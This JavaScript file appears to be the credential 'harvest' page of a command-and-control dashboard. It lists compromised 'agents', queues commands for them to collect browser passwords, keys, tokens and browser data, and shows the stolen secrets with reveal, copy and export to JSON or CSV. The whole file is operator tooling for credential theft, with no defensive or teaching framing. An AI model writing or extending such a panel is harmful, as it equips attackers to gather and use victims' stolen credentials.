/* ============================================================
   Harvest Page — filters, trigger, export, copy/reveal values
   ============================================================ */

let harvestItems = [];

document.addEventListener('DOMContentLoaded', async () => {
    await populateAgents();
    wireEvents();
    await Promise.all([loadSummary(), loadItems()]);
});

function wireEvents() {
    $('refreshHarvestBtn').addEventListener('click', () => {
        loadSummary().catch(console.error);
        loadItems().catch(console.error);
    });
    ['harvestAgentFilter', 'harvestTypeFilter', 'harvestLimit', 'harvestRedact'].forEach(id => {
        $(id).addEventListener('change', () => loadItems().catch(console.error));
    });
    let timer = null;
    $('harvestSearch').addEventListener('input', () => {
        clearTimeout(timer);
        timer = setTimeout(() => loadItems().catch(console.error), 300);
    });
    $('triggerHarvestBtn').addEventListener('click', () => triggerHarvest().catch(console.error));
    $('exportJsonBtn').addEventListener('click', exportJson);
    $('exportCsvBtn').addEventListener('click', exportCsv);
}

function $(id) { return document.getElementById(id); }

async function populateAgents() {
    const data = await apiFetch('/api/agents');
    const ids = (data && data.agents) || [];
    const options = '<option value="">All Agents</option>' + ids.map(id => {
        const div = document.createElement('div');
        div.textContent = String(id);
        return `<option value="${div.innerHTML}">${div.innerHTML}</option>`;
    }).join('');
    const filter = $('harvestAgentFilter');
    if (filter) filter.innerHTML = options;
    const trigger = $('triggerAgentSelect');
    if (trigger) trigger.innerHTML = '<option value="">Select agent...</option>' + ids.map(id => {
        const div = document.createElement('div');
        div.textContent = String(id);
        return `<option value="${div.innerHTML}">${div.innerHTML}</option>`;
    }).join('');
}

async function loadSummary() {
    const data = await apiFetch('/api/dashboard/harvest/summary');
    if (!data) return;
    const byType = data.by_type || {};
    const set = (id, v) => { const el = $(id); if (el) el.textContent = formatNumber(v || 0); };
    set('harvestTotal', data.total);
    set('harvestBrowser', byType.browser_credential);
    set('harvestKeys', byType.key_or_token);
    set('harvestBrowserData', byType.browser_data);
}

async function loadItems() {
    const params = new URLSearchParams();
    const agent = $('harvestAgentFilter').value;
    const type = $('harvestTypeFilter').value;
    const q = $('harvestSearch').value.trim();
    const limit = $('harvestLimit').value;
    const redact = $('harvestRedact').checked;
    if (agent) params.set('agent_id', agent);
    if (type) params.set('type', type);
    if (q) params.set('q', q);
    if (limit) params.set('limit', limit);
    if (redact) params.set('redact', '1');
    const data = await apiFetch('/api/dashboard/harvest/items?' + params.toString());
    harvestItems = (data && data.items) || [];
    renderItems(data);
}

function renderItems(data) {
    const list = $('harvestItemsList');
    const badge = $('harvestCountBadge');
    if (badge) badge.textContent = `${harvestItems.length} / ${data ? data.total : 0}`;
    if (!list) return;
    if (!harvestItems.length) {
        list.innerHTML = '<div class="empty-state">No harvest items match this filter. Trigger a harvest from an agent.</div>';
        return;
    }
    list.innerHTML = harvestItems.map((item, idx) => {
        const d = (item.data && typeof item.data === 'object') ? item.data : { value: item.data };
        const identifier = d.identifier || d.username || d.url || d.host || d.name || d.browser || d.key_type || 'item';
        const sourcePath = d.path || d.source || d.browser || d.profile || '';
        const secret = d.password !== undefined ? d.password
            : d.content !== undefined ? d.content
            : d.value !== undefined ? d.value
            : d.content_b64 !== undefined ? d.content_b64
            : JSON.stringify(d, null, 2);
        const type = item.harvest_type || 'unknown';
        const typeClass = type === 'browser_credential' ? 'badge-red' : type === 'key_or_token' ? 'badge-amber' : 'badge-blue';
        const secretText = typeof secret === 'string' ? secret : JSON.stringify(secret, null, 2);
        const ts = item.created_at ? new Date(item.created_at * 1000).toLocaleString() : '--';
        const agentHtml = item.agent_id
            ? `<a href="/agents/${encodeURIComponent(item.agent_id)}" style="color:var(--accent-hover);font-family:var(--font-mono);font-size:11px">${escapeHtml(agentLabel(item.agent_id))}</a>`
            : '<span class="text-muted">—</span>';
        return `
            <div class="harvest-card" data-index="${idx}">
                <div class="harvest-card-head">
                    <div style="min-width:0">
                        <div style="display:flex;align-items:center;gap:8px;flex-wrap:wrap">
                            <span class="badge ${typeClass}">${escapeHtml(type)}</span>
                            <span style="font-size:13px;font-weight:600;color:var(--text-primary)">${escapeHtml(identifier)}</span>
                        </div>
                        <div class="card-subtitle" style="margin-top:5px">
                            Agent ${agentHtml}${sourcePath ? ' · ' + escapeHtml(String(sourcePath).slice(0, 80)) : ''}
                        </div>
                    </div>
                    <span class="feed-time">${escapeHtml(ts)}</span>
                </div>
                <div class="harvest-value" data-secret="${escapeHtml(secretText)}">${escapeHtml(secretText)}</div>
                <div class="value-actions">
                    <button class="btn btn-sm" data-toggle-secret="${idx}">Hide value</button>
                    <button class="btn btn-sm" data-copy-secret="${idx}">Copy</button>
                    <button class="btn btn-sm" data-copy-json="${idx}">Copy JSON</button>
                </div>
            </div>`;
    }).join('');

    list.querySelectorAll('[data-toggle-secret]').forEach(btn => btn.addEventListener('click', () => {
        const card = btn.closest('.harvest-card');
        const valEl = card.querySelector('.harvest-value');
        const hidden = valEl.dataset.hidden === '1';
        if (hidden) {
            valEl.textContent = valEl.dataset.secret;
            valEl.dataset.hidden = '0';
            btn.textContent = 'Hide value';
        } else {
            valEl.textContent = '••••••••••••••••';
            valEl.dataset.hidden = '1';
            btn.textContent = 'Show value';
        }
    }));
    list.querySelectorAll('[data-copy-secret]').forEach(btn => btn.addEventListener('click', async () => {
        const card = btn.closest('.harvest-card');
        await copyToClipboard(card.querySelector('.harvest-value').dataset.secret);
        showToast('Value copied', '', 'success');
    }));
    list.querySelectorAll('[data-copy-json]').forEach(btn => btn.addEventListener('click', async () => {
        const idx = Number(btn.dataset.copyJson);
        await copyToClipboard(JSON.stringify(harvestItems[idx], null, 2));
        showToast('Item JSON copied', '', 'success');
    }));
}

function agentLabel(agentId) {
    return String(agentId || '');
}

async function triggerHarvest() {
    const agentId = $('triggerAgentSelect').value;
    if (!agentId) {
        showToast('Select an agent first', '', 'warning');
        return;
    }
    const sources = ['browser_creds', 'keys', 'browser_data'].filter(s => $(`trig_${s}`) && $(`trig_${s}`).checked);
    const body = { agent_id: agentId };
    if (sources.length) body.sources = sources;
    const btn = $('triggerHarvestBtn');
    btn.disabled = true;
    try {
        const data = await apiSend('/api/dashboard/harvest/trigger', 'POST', body);
        showToast('Harvest command queued', data.command_id ? `Command ${String(data.command_id).slice(0, 8)}` : '', 'success');
        setTimeout(() => {
            loadSummary().catch(() => {});
            loadItems().catch(() => {});
        }, 3000);
    } catch (e) {
        showToast('Trigger failed', e.message || '', 'error');
    } finally {
        btn.disabled = false;
    }
}

function downloadFile(filename, content, type) {
    const blob = new Blob([content], { type });
    const url = URL.createObjectURL(blob);
    const a = document.createElement('a');
    a.href = url;
    a.download = filename;
    document.body.appendChild(a);
    a.click();
    document.body.removeChild(a);
    URL.revokeObjectURL(url);
}

function exportJson() {
    downloadFile('harvest-items.json', JSON.stringify(harvestItems, null, 2), 'application/json');
}

function exportCsv() {
    const rows = ['id,agent_id,harvest_type,created_at,data'];
    const esc = (v) => `"${String(v === null || v === undefined ? '' : v).replace(/"/g, '""')}"`;
    for (const item of harvestItems) {
        rows.push([
            item.id,
            item.agent_id,
            item.harvest_type,
            item.created_at,
            typeof item.data === 'string' ? item.data : JSON.stringify(item.data),
        ].map(esc).join(','));
    }
    downloadFile('harvest-items.csv', rows.join('\n'), 'text/csv');
}

function escapeHtml(str) {
    if (str === null || str === undefined) return '';
    const div = document.createElement('div');
    div.textContent = String(str);
    return div.innerHTML;
}
